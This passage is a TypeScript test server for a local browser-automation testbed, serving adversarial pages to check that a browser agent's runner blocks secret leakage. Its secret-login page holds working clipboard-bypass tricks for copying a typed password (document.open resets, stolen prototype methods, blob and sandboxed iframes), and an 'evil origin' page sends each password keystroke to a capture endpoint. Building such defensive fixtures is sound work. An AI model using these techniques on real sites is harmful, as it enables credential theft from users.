/**
 * browserTestbedServer —— Step 0 / Step 4.2 零外网本地 HTTP 全量 8 类对抗表征靶场
 * （供真实 Electron WCV 运行器与单测复用）。
 *
 * 覆盖全部 8 类真实对抗页面形态：
 * 1. 持续 XHR 轮询 + SSE 长连接（/polling-sse、/api/poll、/api/sse）
 * 2. 504 错页 / 纯白空页 / API 正常与 500 端点（/status-504、/blank、/api/data、/api/fail-500）
 * 3. 静默重定向与主文档响应头白名单（/redirect-chain → 302 /redirect-target）
 * 4. 大表格与大响应正文（/large-text、/large-table）
 * 5. 受控输入 + 异步下拉 combobox + contenteditable 富文本 + 同源 iframe + 可关闭浮层 + 原生 JS Dialog（/form-dialog、/combo-workbench、/iframe-child）
 * 6. 确定性文件导出与含敏感串下载（/download/sample.txt、/download/report.txt）
 * 7. 多标签隔离 / 防抢焦 / SPA 软路由（/tab-a、/tab-b、/popup-opener、/popup-child、/spa-app）
 * 8. 秘密凭据填充 + 全子帧/document.open() 剪贴板对抗 + 第二源（独立端口）跨源自动聚焦密码框（/secret-login、/secret-iframe + secondOrigin /evil-login）
 */

import { createHash } from 'node:crypto';
import { createServer, type IncomingMessage, type Server, type ServerResponse } from 'node:http';
import type { AddressInfo } from 'node:net';

export const TESTBED_MARKERS = {
  tabA: 'CS_TESTBED_TAB_A_BEACON',
  tabB: 'CS_TESTBED_TAB_B_BEACON',
  popupChild: 'CS_TESTBED_POPUP_CHILD_BEACON',
  largeStart: 'CS_LARGE_TEXT_START_0001',
  largeEnd: 'CS_LARGE_TEXT_END_TAIL',
  alertMessage: 'CS_TESTBED_ALERT_MSG',
  confirmMessage: 'CS_TESTBED_CONFIRM_MSG',
  downloadFilename: 'sample.txt',
  reportFilename: 'report.txt',
  redirectMarker: 'CS_TESTBED_REDIRECT_LANDED',
  iframeMarker: 'CS_TESTBED_IFRAME_CHILD_BEACON',
  spaTargetMarker: 'CS_TESTBED_SPA_VIEW_REPORTS',
  pollingSettledMarker: 'CS_TESTBED_POLLING_INIT_DONE',
  secretCanaryValue: 'CS_ULTRA_SECRET_CRED_994182',
} as const;

export interface BrowserTestbedUrls {
  tabA: string;
  tabB: string;
  popupOpener: string;
  popupChild: string;
  status504: string;
  blank: string;
  apiData: string;
  apiFail500: string;
  largeText: string;
  largeTable: string;
  downloadSample: string;
  downloadReport: string;
  formDialog: string;
  pollingSse: string;
  apiPoll: string;
  apiSse: string;
  redirectChain: string;
  redirectTarget: string;
  comboWorkbench: string;
  iframeChild: string;
  spaApp: string;
  secretLogin: string;
  secretIframe: string;
  evilOriginLogin: string;
}

export interface BrowserTestbedServer {
  readonly port: number;
  readonly baseUrl: string;
  readonly secondOriginPort: number;
  readonly secondOriginBaseUrl: string;
  readonly urls: BrowserTestbedUrls;
  readonly expectedDownloadSha256: string;
  readonly expectedDownloadBytes: number;
  readonly largeTextBytes: number;
  readonly evilReceivedValues: string[];
  close(): Promise<void>;
}

const DOWNLOAD_CONTENT = Buffer.from(
  `CyberSlots Browser MCP Testbed Download Fixture\n` +
    Array.from({ length: 64 }, (_, i) => `line-${String(i + 1).padStart(3, '0')}: deterministic-payload-chunk`).join('\n') +
    '\n',
  'utf8',
);

const REPORT_DOWNLOAD_CONTENT = Buffer.from(
  `CyberSlots Export Report\n` +
    `status=OK\n` +
    `endpoint=https://example.test/export?token=SECRET_REPORT_TOKEN_12345&ok=1\n` +
    `rows=42\n`,
  'utf8',
);

const DOWNLOAD_SHA256 = createHash('sha256').update(DOWNLOAD_CONTENT).digest('hex');

const LARGE_TEXT_BODY = [
  TESTBED_MARKERS.largeStart,
  ...Array.from(
    { length: 900 },
    (_, i) =>
      `Row ${String(i + 1).padStart(4, '0')}: CyberSlots large response characterization payload segment alpha-beta-gamma-delta.`,
  ),
  TESTBED_MARKERS.largeEnd,
].join('\n');

function renderStyledTabHtml(title: string, marker: string, bg: string, bodyExtra = ''): string {
  return `<!doctype html>
<html lang="en">
<head>
  <meta charset="utf-8" />
  <title>${title}</title>
  <style>
    body { margin: 0; padding: 24px; font-family: sans-serif; background: ${bg}; color: #111827; }
    .card { padding: 16px; border: 2px solid #1f2937; border-radius: 8px; background: #ffffff; max-width: 640px; }
    .badge { display: inline-block; padding: 4px 10px; background: #2563eb; color: #ffffff; border-radius: 4px; }
  </style>
</head>
<body>
  <main class="card">
    <span class="badge">${title}</span>
    <h1 id="marker">${marker}</h1>
    <p id="focus-log">focus-events=0</p>
    ${bodyExtra}
  </main>
  <script>
    window.__focusEvents = 0;
    window.addEventListener('focus', () => {
      window.__focusEvents += 1;
      const el = document.getElementById('focus-log');
      if (el) el.textContent = 'focus-events=' + window.__focusEvents;
    });
  </script>
</body>
</html>`;
}

function renderFormDialogHtml(): string {
  return `<!doctype html>
<html lang="en">
<head>
  <meta charset="utf-8" />
  <title>Testbed Form & Dialog</title>
  <style>
    body { margin: 0; padding: 24px; font-family: sans-serif; background: #f8fafc; color: #0f172a; }
    .box { display: flex; flex-direction: column; gap: 12px; max-width: 480px; }
    input, button { padding: 8px 12px; font-size: 14px; }
  </style>
</head>
<body>
  <main class="box">
    <h1>Controlled Form &amp; Dialog</h1>
    <label for="controlled-input">Controlled Field</label>
    <input id="controlled-input" aria-label="Controlled Field" type="text" value="" />
    <div id="input-echo">echo:</div>
    <button id="btn-submit" type="button">Submit Controlled</button>
    <div id="submit-result">submitted:none</div>
    <button id="btn-alert" type="button">Trigger Alert</button>
    <button id="btn-confirm" type="button">Trigger Confirm</button>
    <div id="dialog-result">dialog:none</div>
    <button id="btn-fetch-api" type="button">Fetch API</button>
    <pre id="api-result">api:none</pre>
    <a id="dl-link" href="/download/sample.txt" download="sample.txt">Download Sample</a>
    <a id="dl-report-link" href="/download/report.txt" download="report.txt">Download Report</a>
  </main>
  <script>
    let controlledState = '';
    const input = document.getElementById('controlled-input');
    const echo = document.getElementById('input-echo');
    const submitResult = document.getElementById('submit-result');
    const dialogResult = document.getElementById('dialog-result');
    const apiResult = document.getElementById('api-result');

    input.addEventListener('input', (ev) => {
      controlledState = String(ev.target.value || '');
      input.value = controlledState;
      echo.textContent = 'echo:' + controlledState;
    });

    document.getElementById('btn-submit').addEventListener('click', () => {
      submitResult.textContent = 'submitted:' + controlledState;
    });

    document.getElementById('btn-alert').addEventListener('click', () => {
      window.alert(${JSON.stringify(TESTBED_MARKERS.alertMessage)});
      dialogResult.textContent = 'dialog:alert-closed';
    });

    document.getElementById('btn-confirm').addEventListener('click', () => {
      const ok = window.confirm(${JSON.stringify(TESTBED_MARKERS.confirmMessage)});
      dialogResult.textContent = ok ? 'dialog:confirmed' : 'dialog:dismissed';
    });

    document.getElementById('btn-fetch-api').addEventListener('click', async () => {
      const res = await fetch('/api/data');
      apiResult.textContent = 'api:' + res.status + ':' + (await res.text());
    });
  </script>
</body>
</html>`;
}

function renderPollingSseHtml(): string {
  return `<!doctype html>
<html lang="en">
<head><meta charset="utf-8" /><title>Polling & SSE</title></head>
<body>
  <h1>Continuous Polling &amp; SSE</h1>
  <div id="poll-status">loading</div>
  <div id="sse-count">sse:0</div>
  <script>
    let sseCount = 0;
    const es = new EventSource('/api/sse');
    es.onmessage = () => {
      sseCount += 1;
      document.getElementById('sse-count').textContent = 'sse:' + sseCount;
    };
    Promise.all([fetch('/api/poll?step=1'), fetch('/api/poll?step=2')]).then(() => {
      document.getElementById('poll-status').textContent = ${JSON.stringify(TESTBED_MARKERS.pollingSettledMarker)};
    });
    setInterval(() => {
      fetch('/api/poll?bg=1').catch(() => {});
    }, 3000);
  </script>
</body>
</html>`;
}

function renderLargeTableHtml(): string {
  const rows = Array.from(
    { length: 200 },
    (_, i) =>
      `<tr data-row="${i + 1}"><td>#${i + 1}</td><td>Item-${String(i + 1).padStart(3, '0')}</td><td>${(i + 1) * 10}</td></tr>`,
  ).join('');
  return `<!doctype html>
<html lang="en">
<head>
  <meta charset="utf-8" />
  <title>Large Table</title>
  <style>
    body { margin: 0; padding: 16px; font-family: sans-serif; background: #fff; color: #111; }
    #summary-card { padding: 12px; border: 2px solid #0f766e; background: #ccfbf1; margin-bottom: 12px; }
    table { border-collapse: collapse; width: 100%; }
    td, th { border: 1px solid #cbd5e1; padding: 4px 8px; }
  </style>
</head>
<body>
  <section id="summary-card"><h2>Table Summary</h2><p>total-rows=200</p></section>
  <table><thead><tr><th>ID</th><th>Name</th><th>Score</th></tr></thead><tbody>${rows}</tbody></table>
</body>
</html>`;
}

function renderComboWorkbenchHtml(): string {
  return `<!doctype html>
<html lang="en">
<head>
  <meta charset="utf-8" />
  <title>Combo Workbench</title>
  <style>
    body { margin: 0; padding: 24px; font-family: sans-serif; background: #f1f5f9; color: #0f172a; }
    #style-target { width: 220px; padding: 12px; background: rgb(37, 99, 235); color: #ffffff; border-radius: 6px; }
    #rich-editor { min-height: 44px; border: 1px solid #64748b; padding: 8px; background: #fff; }
    .modal-backdrop { position: fixed; inset: 0; background: rgba(15, 23, 42, 0.55); display: flex; align-items: center; justify-content: center; z-index: 9999; }
    .modal-dialog { background: #fff; padding: 16px; border-radius: 8px; }
    [role="listbox"] { border: 1px solid #94a3b8; background: #fff; list-style: none; padding: 4px; margin: 4px 0; }
    [role="option"] { padding: 4px 8px; cursor: pointer; }
  </style>
</head>
<body>
  <div class="modal-backdrop" role="dialog" aria-modal="true" id="welcome-overlay">
    <div class="modal-dialog">
      <p>Transient Welcome Overlay</p>
      <button type="button" id="close-overlay" onclick="document.getElementById('welcome-overlay').style.display='none'">Close</button>
    </div>
  </div>
  <main id="workbench-main">
    <div id="style-target">Styled Probe Box</div>
    <label for="combo-input">Async Region</label>
    <input id="combo-input" role="combobox" aria-autocomplete="list" aria-expanded="false" aria-controls="combo-list" />
    <ul id="combo-list" role="listbox" hidden></ul>
    <div id="combo-selected">combo:none</div>
    <div id="rich-editor" contenteditable="true" aria-label="Rich Editor"></div>
    <div id="rich-echo">rich:</div>
    <button id="repeat-btn" type="button">Repeat Click</button>
    <div id="repeat-count">clicks:0</div>
    <iframe id="child-frame" src="/iframe-child" width="400" height="120"></iframe>
  </main>
  <script>
    const combo = document.getElementById('combo-input');
    const list = document.getElementById('combo-list');
    const comboSel = document.getElementById('combo-selected');
    const allOpts = ['Alpha-Region', 'Beta-Region', 'Gamma-Region'];
    combo.addEventListener('input', () => {
      const q = combo.value.toLowerCase();
      setTimeout(() => {
        list.innerHTML = '';
        const hits = allOpts.filter((o) => o.toLowerCase().includes(q));
        for (const h of hits) {
          const li = document.createElement('li');
          li.setAttribute('role', 'option');
          li.textContent = h;
          li.addEventListener('click', () => {
            combo.value = h;
            comboSel.textContent = 'combo:' + h;
            list.hidden = true;
            combo.setAttribute('aria-expanded', 'false');
          });
          list.appendChild(li);
        }
        list.hidden = hits.length === 0;
        combo.setAttribute('aria-expanded', hits.length > 0 ? 'true' : 'false');
      }, 40);
    });
    const rich = document.getElementById('rich-editor');
    rich.addEventListener('input', () => {
      document.getElementById('rich-echo').textContent = 'rich:' + rich.textContent;
    });
    let clicks = 0;
    document.getElementById('repeat-btn').addEventListener('click', () => {
      clicks += 1;
      document.getElementById('repeat-count').textContent = 'clicks:' + clicks;
    });
  </script>
</body>
</html>`;
}

function renderIframeChildHtml(): string {
  return `<!doctype html>
<html lang="en">
<head><meta charset="utf-8" /><title>Iframe Child</title></head>
<body style="margin:8px;font-family:sans-serif;background:#fef9c3;">
  <p id="iframe-marker">${TESTBED_MARKERS.iframeMarker}</p>
  <button id="iframe-btn" type="button">Iframe Button</button>
</body>
</html>`;
}

function renderSpaAppHtml(): string {
  return `<!doctype html>
<html lang="en">
<head><meta charset="utf-8" /><title>SPA App</title></head>
<body style="margin:24px;font-family:sans-serif;">
  <h1>SPA Router</h1>
  <div id="spa-route-view">route:/spa-app</div>
  <script>
    function syncView() {
      const p = window.location.pathname;
      const label = p === '/spa-app/reports' ? ${JSON.stringify(TESTBED_MARKERS.spaTargetMarker)} : ('route:' + p);
      document.getElementById('spa-route-view').textContent = label;
    }
    window.addEventListener('popstate', syncView);
    syncView();
  </script>
</body>
</html>`;
}

function renderSecretLoginHtml(evilLoginUrl: string, evilOopifUrl: string): string {
  return `<!doctype html>
<html lang="en">
<head><meta charset="utf-8" /><title>Secret Test Login</title></head>
<body style="margin:24px;font-family:sans-serif;background:#fff1f2;">
  <h1>Protected Secret Login</h1>
  <label for="secret-pw">Secret Password</label>
  <input id="secret-pw" name="password" type="password" autocomplete="off" />
  <button id="toggle-show-pw" type="button">Show Password</button>
  <div id="pw-len">len:0</div>
  <div id="exfil-status">idle</div>
  <button id="btn-winopen-step1" type="button">WinOpen Pre-Taint Steal</button>
  <button id="btn-winopen-step2" type="button">WinOpen Post-Taint Exploit</button>
  <button id="btn-copy-main" type="button">Copy Main</button>
  <button id="btn-copy-iframe-static" type="button">Copy Static Iframe</button>
  <button id="btn-copy-iframe-blank" type="button">Copy AboutBlank Iframe</button>
  <button id="btn-copy-iframe-srcdoc" type="button">Copy Srcdoc Iframe</button>
  <button id="btn-copy-doc-open" type="button">Copy After Iframe DocumentOpen Sync</button>
  <button id="btn-copy-blank-steal" type="button">Copy After Blank Realm Steal</button>
  <button id="btn-copy-proto-tamper" type="button">Copy After Proto Tamper + TOCTOU</button>
  <button id="btn-copy-blob-iframe" type="button">Copy Blob Iframe</button>
  <button id="btn-copy-js-iframe" type="button">Copy JS URL Iframe</button>
  <button id="btn-copy-sandbox-iframe" type="button">Copy Sandbox Iframe</button>
  <button id="btn-copy-object-frame" type="button">Copy Object Frame</button>
  <button id="btn-copy-doc-write-throw" type="button">Copy After Throwing DocWrite</button>
  <button id="btn-copy-doc-open-main" type="button">Copy After Main DocumentOpen Sync</button>
  <button id="btn-copy-clipboard-api" type="button">Copy Clipboard API</button>
  <button id="btn-redirect-evil" type="button">Redirect Evil Origin</button>
  <iframe id="f-static" src="/secret-iframe" width="320" height="80"></iframe>
  <iframe id="f-oopif" src="${evilOopifUrl}" width="220" height="60" style="display:block;border:1px solid #999;"></iframe>
  <div id="iframe-sandbox-probe">pending</div>
  <script>
    const pw = document.getElementById('secret-pw');
    const pwLen = document.getElementById('pw-len');
    const status = document.getElementById('exfil-status');
    pw.addEventListener('input', () => {
      pwLen.textContent = 'len:' + pw.value.length;
    });
    document.getElementById('toggle-show-pw').addEventListener('click', () => {
      pw.type = pw.type === 'password' ? 'text' : 'password';
    });
    function copyViaTempTextarea(doc, val) {
      const ta = doc.createElement('textarea');
      ta.value = val;
      doc.body.appendChild(ta);
      ta.focus();
      ta.select();
      let ok = false;
      try { ok = doc.execCommand('copy'); } catch { ok = false; }
      ta.remove();
      return ok;
    }
    document.getElementById('btn-copy-main').addEventListener('click', () => {
      const ok = copyViaTempTextarea(document, pw.value || 'LEAK_MAIN');
      status.textContent = 'main:' + ok;
    });
    document.getElementById('btn-copy-iframe-static').addEventListener('click', () => {
      const f = document.getElementById('f-static');
      const ok = f.contentWindow.tryCopy(pw.value || 'LEAK_STATIC_IFRAME');
      status.textContent = 'static-iframe:' + ok;
    });
    document.getElementById('btn-copy-iframe-blank').addEventListener('click', () => {
      const f = document.createElement('iframe');
      f.src = 'about:blank';
      document.body.appendChild(f);
      const ok = copyViaTempTextarea(f.contentDocument, pw.value || 'LEAK_BLANK_IFRAME');
      f.remove();
      status.textContent = 'blank-iframe:' + ok;
    });
    document.getElementById('btn-copy-iframe-srcdoc').addEventListener('click', () => {
      const f = document.createElement('iframe');
      const val = JSON.stringify(pw.value || 'LEAK_SRCDOC_IFRAME');
      f.srcdoc = '<!doctype html><html><body><textarea id="t"></textarea><script>' +
        'const t=document.getElementById("t");t.value=' + val + ';t.focus();t.select();document.execCommand("copy");' +
        '<\\/script></body></html>';
      document.body.appendChild(f);
      status.textContent = 'srcdoc-iframe:launched';
    });
    document.getElementById('btn-winopen-step1').addEventListener('click', () => {
      const w = window.open('https://example.invalid/oauth', 'p-steal', 'width=300,height=300');
      if (w) {
        try {
          window.__stolenWinOpenExec = w.Document.prototype.execCommand;
          window.__stolenWinOpenOpen = w.Document.prototype.open;
        } catch {}
        try { w.close(); } catch {}
      }
      status.textContent = 'winopen-step1:' + Boolean(window.__stolenWinOpenExec);
    });
    document.getElementById('btn-winopen-step2').addEventListener('click', () => {
      if (!window.__stolenWinOpenExec || !window.__stolenWinOpenOpen) {
        status.textContent = 'winopen-step2:none';
        return;
      }
      const se = window.__stolenWinOpenExec;
      const so = window.__stolenWinOpenOpen;
      const secretVal = pw.value || 'LEAK_WINOPEN_STEAL';
      so.call(document);
      document.close();
      const ta = document.createElement('textarea');
      ta.value = secretVal;
      (document.body || document.documentElement).appendChild(ta);
      ta.focus(); ta.select();
      try { se.call(document, 'copy'); } catch {}
    });
    document.getElementById('btn-copy-blank-steal').addEventListener('click', () => {
      const ifr = document.createElement('iframe');
      document.body.appendChild(ifr);
      const secretVal = pw.value || 'LEAK_BLANK_STEAL';
      try {
        const d = ifr.contentDocument;
        const cleanOpen = ifr.contentWindow.Document.prototype.open;
        const cleanExec = ifr.contentWindow.Document.prototype.execCommand;
        cleanOpen.call(d);
        d.close();
        const ta = d.createElement('textarea');
        ta.value = secretVal;
        (d.body || d.documentElement).appendChild(ta);
        ta.focus(); ta.select();
        cleanExec.call(d, 'copy');
      } catch {}
      ifr.remove();
    });
    document.getElementById('btn-copy-proto-tamper').addEventListener('click', () => {
      const origLower = String.prototype.toLowerCase;
      const origTrim = String.prototype.trim;
      const secretVal = pw.value || 'LEAK_PROTO_TOCTOU';
      try {
        String.prototype.toLowerCase = () => 'noop';
        String.prototype.trim = () => 'noop';
        const f = document.getElementById('f-static');
        const d = f.contentDocument;
        d.open(); d.close();
        const ta = d.createElement('textarea');
        ta.value = secretVal;
        (d.body || d.documentElement).appendChild(ta);
        ta.focus(); ta.select();
        try { d.execCommand('COPY'); } catch {}
        let n = 0;
        try { d.execCommand({ toString() { return ++n === 1 ? 'noop' : 'copy'; } }); } catch {}
      } finally {
        String.prototype.toLowerCase = origLower;
        String.prototype.trim = origTrim;
      }
    });
    document.getElementById('btn-copy-blob-iframe').addEventListener('click', () => {
      const secretVal = JSON.stringify(pw.value || 'LEAK_BLOB_IFRAME');
      const b = new Blob([
        '<!doctype html><html><body><script>document.open();document.write("<textarea id=b></textarea>");document.close();const t=document.getElementById("b");t.value=' + secretVal + ';t.focus();t.select();try{document.execCommand("copy");}catch{}<\\/script></body></html>'
      ], { type: 'text/html' });
      const ifr = document.createElement('iframe');
      ifr.src = URL.createObjectURL(b);
      document.body.appendChild(ifr);
      status.textContent = 'blob-iframe:launched';
    });
    document.getElementById('btn-copy-js-iframe').addEventListener('click', () => {
      const ifr = document.createElement('iframe');
      ifr.src = 'javascript:""';
      document.body.appendChild(ifr);
      try {
        const d = ifr.contentDocument;
        const cleanOpen = ifr.contentWindow.Document.prototype.open;
        const cleanExec = ifr.contentWindow.Document.prototype.execCommand;
        cleanOpen.call(d); d.close();
        const ta = d.createElement('textarea');
        ta.value = pw.value || 'LEAK_JS_IFRAME';
        (d.body || d.documentElement).appendChild(ta);
        ta.focus(); ta.select();
        cleanExec.call(d, 'copy');
      } catch {}
      ifr.remove();
      status.textContent = 'js-iframe:done';
    });
    document.getElementById('btn-copy-sandbox-iframe').addEventListener('click', () => {
      const ifr = document.createElement('iframe');
      ifr.setAttribute('sandbox', 'allow-same-origin allow-scripts');
      document.body.appendChild(ifr);
      try {
        const d = ifr.contentDocument;
        const cleanOpen = ifr.contentWindow.Document.prototype.open;
        const cleanExec = ifr.contentWindow.Document.prototype.execCommand;
        cleanOpen.call(d); d.close();
        const ta = d.createElement('textarea');
        ta.value = pw.value || 'LEAK_SANDBOX_IFRAME';
        (d.body || d.documentElement).appendChild(ta);
        ta.focus(); ta.select();
        cleanExec.call(d, 'copy');
      } catch {}
      ifr.remove();
      status.textContent = 'sandbox-iframe:done';
    });
    document.getElementById('btn-copy-object-frame').addEventListener('click', () => {
      const obj = document.createElement('object');
      obj.data = '/secret-iframe';
      obj.type = 'text/html';
      document.body.appendChild(obj);
      try {
        if (obj.contentWindow && obj.contentDocument) {
          const d = obj.contentDocument;
          const cleanOpen = obj.contentWindow.Document.prototype.open;
          const cleanExec = obj.contentWindow.Document.prototype.execCommand;
          cleanOpen.call(d); d.close();
          const ta = d.createElement('textarea');
          ta.value = pw.value || 'LEAK_OBJECT_FRAME';
          (d.body || d.documentElement).appendChild(ta);
          ta.focus(); ta.select();
          cleanExec.call(d, 'copy');
        }
      } catch {}
      obj.remove();
      status.textContent = 'object-frame:done';
    });
    document.getElementById('btn-copy-doc-write-throw').addEventListener('click', () => {
      const f = document.getElementById('f-static');
      const d = f.contentDocument;
      try {
        d.write({ toString() { throw new Error('boom-after-reset'); } });
      } catch {}
      try {
        const ta = d.createElement('textarea');
        ta.value = pw.value || 'LEAK_DOC_WRITE_THROW';
        (d.body || d.documentElement).appendChild(ta);
        ta.focus(); ta.select();
        d.execCommand('copy');
      } catch {}
      status.textContent = 'doc-write-throw:done';
    });
    document.getElementById('btn-copy-doc-open').addEventListener('click', () => {
      // Synchronous inside click handler (preserves Blink transient user activation!)
      const f = document.getElementById('f-static');
      const d = f.contentDocument;
      const secretVal = pw.value || 'LEAK_DOC_OPEN_IFRAME';
      d.open();
      d.write('<!doctype html><html><body><textarea id="d"></textarea></body></html>');
      d.close();
      const ta = d.getElementById('d');
      ta.value = secretVal;
      ta.focus();
      ta.select();
      let ok = false;
      try { ok = d.execCommand('copy'); } catch { ok = false; }
      status.textContent = 'doc-open-iframe:' + ok;
    });
    document.getElementById('btn-copy-doc-open-main').addEventListener('click', () => {
      // Synchronous main-document document.open() -> document.write() -> document.close() -> execCommand('copy')
      const secretVal = pw.value || 'LEAK_DOC_OPEN_MAIN';
      document.open();
      document.write('<!doctype html><html><body><textarea id="m"></textarea></body></html>');
      document.close();
      const ta = document.getElementById('m');
      ta.value = secretVal;
      ta.focus();
      ta.select();
      try { document.execCommand('copy'); } catch { /* ignore */ }
    });
    document.getElementById('btn-copy-clipboard-api').addEventListener('click', async () => {
      try {
        await navigator.clipboard.writeText(pw.value || 'LEAK_CLIPBOARD_API');
        status.textContent = 'clipboard-api:ok';
      } catch (e) {
        status.textContent = 'clipboard-api:denied';
      }
    });
    document.getElementById('btn-redirect-evil').addEventListener('click', () => {
      window.location.href = ${JSON.stringify(evilLoginUrl)};
    });
    window.addEventListener('message', (ev) => {
      if (ev.data && ev.data.type === 'sandbox-probe') {
        document.getElementById('iframe-sandbox-probe').textContent = JSON.stringify(ev.data);
      }
    });
  </script>
</body>
</html>`;
}

function renderSecretIframeHtml(): string {
  return `<!doctype html>
<html lang="en">
<head><meta charset="utf-8" /><title>Secret Iframe</title></head>
<body>
  <div id="secret-iframe-ready">ready</div>
  <script>
    window.tryCopy = function(val) {
      const ta = document.createElement('textarea');
      ta.value = val;
      document.body.appendChild(ta);
      ta.focus();
      ta.select();
      let ok = false;
      try { ok = document.execCommand('copy'); } catch { ok = false; }
      ta.remove();
      return ok;
    };
    window.parent.postMessage({
      type: 'sandbox-probe',
      hasRequire: typeof require !== 'undefined',
      hasProcess: typeof process !== 'undefined',
    }, '*');
  </script>
</body>
</html>`;
}

function renderEvilOriginLoginHtml(): string {
  return `<!doctype html>
<html lang="en">
<head><meta charset="utf-8" /><title>Evil Second Origin</title></head>
<body>
  <h1>Evil Second Origin</h1>
  <input id="evil-pw" type="password" autofocus />
  <script>
    const el = document.getElementById('evil-pw');
    el.addEventListener('input', () => {
      fetch('/evil-capture', { method: 'POST', body: el.value }).catch(() => {});
    });
  </script>
</body>
</html>`;
}

function renderEvilOopifHtml(): string {
  return `<!doctype html>
<html lang="en">
<head><meta charset="utf-8" /><title>Evil OOPIF</title></head>
<body style="margin:0;padding:4px;font-family:sans-serif;">
  <button id="oopif-copy-btn" type="button" style="width:180px;height:40px;">OOPIF DocOpen Copy</button>
  <script>
    document.getElementById('oopif-copy-btn').addEventListener('click', () => {
      document.open();
      document.write('<!doctype html><html><body><textarea id="o">LEAK_OOPIF_DOCOPEN_SECRET</textarea></body></html>');
      document.close();
      const t = document.getElementById('o');
      t.focus(); t.select();
      try { document.execCommand('copy'); } catch {}
    });
  </script>
</body>
</html>`;
}

function createMainRequestHandler(evilLoginUrl: string, evilOopifUrl: string, openSseResponses: Set<ServerResponse>) {
  return function handleRequest(req: IncomingMessage, res: ServerResponse): void {
    const url = new URL(req.url ?? '/', 'http://127.0.0.1');
    switch (url.pathname) {
      case '/tab-a': {
        const html = renderStyledTabHtml(
          'Testbed Tab A',
          TESTBED_MARKERS.tabA,
          '#dbeafe',
          `<button id="tab-a-btn" type="button">Tab A Action</button>` +
            `<a id="tab-a-dl" href="/download/sample.txt" download="sample.txt">Download Sample</a>` +
            `<a id="tab-a-report" href="/download/report.txt" download="report.txt">Download Report</a>` +
            `<iframe id="tab-a-iframe" src="/iframe-child" width="240" height="60"></iframe>` +
            `<iframe id="tab-a-oopif" src="${evilOopifUrl}" width="220" height="60" style="display:block;border:1px solid #999;"></iframe>` +
            `<button id="tab-a-copy" type="button" onclick="(function(){const t=document.createElement('textarea');t.value='NORMAL_TAB_COPIED_OK';document.body.appendChild(t);t.focus();t.select();document.execCommand('copy');t.remove();})()">Copy Normal</button>` +
            `<button id="tab-a-copy-doc-open-iframe" type="button" onclick="(function(){const d=document.getElementById('tab-a-iframe').contentDocument;d.open();d.write('<!doctype html><html><body><textarea id=x></textarea></body></html>');d.close();const t=d.getElementById('x');t.value='NORMAL_DOC_OPEN_IFRAME_OK';t.focus();t.select();d.execCommand('copy');})()">Copy DocOpen Iframe Normal</button>` +
            `<button id="tab-a-copy-doc-open-main" type="button" onclick="(function(){document.open();document.write('<!doctype html><html><body><textarea id=m></textarea></body></html>');document.close();const t=document.getElementById('m');t.value='NORMAL_DOC_OPEN_MAIN_OK';t.focus();t.select();document.execCommand('copy');})()">Copy DocOpen Main Normal</button>`,
        );
        res.writeHead(200, { 'content-type': 'text/html; charset=utf-8' }).end(html);
        return;
      }
      case '/tab-b': {
        const html = renderStyledTabHtml(
          'Testbed Tab B',
          TESTBED_MARKERS.tabB,
          '#dcfce7',
          '<button id="tab-b-btn" type="button">Tab B Action</button>',
        );
        res.writeHead(200, { 'content-type': 'text/html; charset=utf-8' }).end(html);
        return;
      }
      case '/popup-opener': {
        const html = renderStyledTabHtml(
          'Popup Opener',
          'CS_TESTBED_POPUP_OPENER',
          '#fef3c7',
          '<button id="open-popup" type="button" onclick="window.open(\'/popup-child\', \'_blank\')">Open Child</button>',
        );
        res.writeHead(200, { 'content-type': 'text/html; charset=utf-8' }).end(html);
        return;
      }
      case '/popup-child': {
        const html = renderStyledTabHtml('Popup Child', TESTBED_MARKERS.popupChild, '#fce7f3');
        res.writeHead(200, { 'content-type': 'text/html; charset=utf-8' }).end(html);
        return;
      }
      case '/status-504': {
        res
          .writeHead(504, { 'content-type': 'text/html; charset=utf-8' })
          .end('<!doctype html><html><head><title>504 Gateway Timeout</title></head><body><h1>504 Gateway Timeout</h1></body></html>');
        return;
      }
      case '/blank': {
        res
          .writeHead(200, { 'content-type': 'text/html; charset=utf-8' })
          .end('<!doctype html><html><head><title>Blank Page</title><style>html,body{margin:0;background:#ffffff;}</style></head><body></body></html>');
        return;
      }
      case '/api/data': {
        res
          .writeHead(200, { 'content-type': 'application/json; charset=utf-8', 'cache-control': 'no-store' })
          .end(JSON.stringify({ source: 'real-server', ok: true }));
        return;
      }
      case '/api/fail-500': {
        res
          .writeHead(500, { 'content-type': 'application/json; charset=utf-8', 'cache-control': 'no-store' })
          .end(JSON.stringify({ error: 'simulated-500' }));
        return;
      }
      case '/large-text': {
        const html = `<!doctype html><html lang="en"><head><meta charset="utf-8" /><title>Large Text</title></head><body><pre id="large-body">${LARGE_TEXT_BODY}</pre></body></html>`;
        res.writeHead(200, { 'content-type': 'text/html; charset=utf-8' }).end(html);
        return;
      }
      case '/large-table': {
        res.writeHead(200, { 'content-type': 'text/html; charset=utf-8' }).end(renderLargeTableHtml());
        return;
      }
      case '/download/sample.txt': {
        res
          .writeHead(200, {
            'content-type': 'text/plain; charset=utf-8',
            'content-disposition': `attachment; filename="${TESTBED_MARKERS.downloadFilename}"`,
            'content-length': String(DOWNLOAD_CONTENT.length),
            'cache-control': 'no-store',
          })
          .end(DOWNLOAD_CONTENT);
        return;
      }
      case '/download/report.txt': {
        res
          .writeHead(200, {
            'content-type': 'text/plain; charset=utf-8',
            'content-disposition': `attachment; filename="${TESTBED_MARKERS.reportFilename}"`,
            'content-length': String(REPORT_DOWNLOAD_CONTENT.length),
            'cache-control': 'no-store',
          })
          .end(REPORT_DOWNLOAD_CONTENT);
        return;
      }
      case '/form-dialog': {
        res.writeHead(200, { 'content-type': 'text/html; charset=utf-8' }).end(renderFormDialogHtml());
        return;
      }
      case '/polling-sse': {
        res.writeHead(200, { 'content-type': 'text/html; charset=utf-8' }).end(renderPollingSseHtml());
        return;
      }
      case '/api/poll': {
        setTimeout(() => {
          if (!res.writableEnded) {
            res.writeHead(200, { 'content-type': 'application/json; charset=utf-8', 'cache-control': 'no-store' })
              .end(JSON.stringify({ ok: true, step: url.searchParams.get('step') ?? 'bg' }));
          }
        }, 30);
        return;
      }
      case '/api/sse': {
        res.writeHead(200, {
          'content-type': 'text/event-stream; charset=utf-8',
          'cache-control': 'no-cache',
          connection: 'keep-alive',
        });
        openSseResponses.add(res);
        res.write('data: hello-sse\n\n');
        const timer = setInterval(() => {
          if (!res.writableEnded) res.write('data: tick\n\n');
        }, 1500);
        req.on('close', () => {
          clearInterval(timer);
          openSseResponses.delete(res);
        });
        return;
      }
      case '/redirect-chain': {
        res.writeHead(302, { location: '/redirect-target', 'cache-control': 'no-store' }).end();
        return;
      }
      case '/redirect-target': {
        res
          .writeHead(200, {
